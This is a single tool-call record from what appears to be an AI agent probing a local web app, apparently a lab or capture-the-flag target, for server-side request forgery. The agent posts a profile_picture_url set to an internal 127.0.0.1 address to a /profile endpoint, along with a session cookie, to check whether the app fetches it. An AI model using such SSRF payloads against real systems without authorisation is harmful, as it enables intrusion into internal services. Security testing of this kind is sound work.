# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"重发 SSRF 请求并确认应用是否请求 jump3","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"form":{"email":"t1@example.com","first_name":"T","last_name":"U","profile_picture_url":"http://127.0.0.1:5555/jump3"},"headers":{"Cookie":"session=eyJ1c2VybmFtZSI6InRlc3RlcjEifQ.aw2OBQ.b1iKICCRdyehIdz8t6Amgv8I_is"},"max-body-size":200,"method":"POST","url":"http://127.0.0.1:32822/profile"},"identifier":"ssrf_retry_jump3"}
```

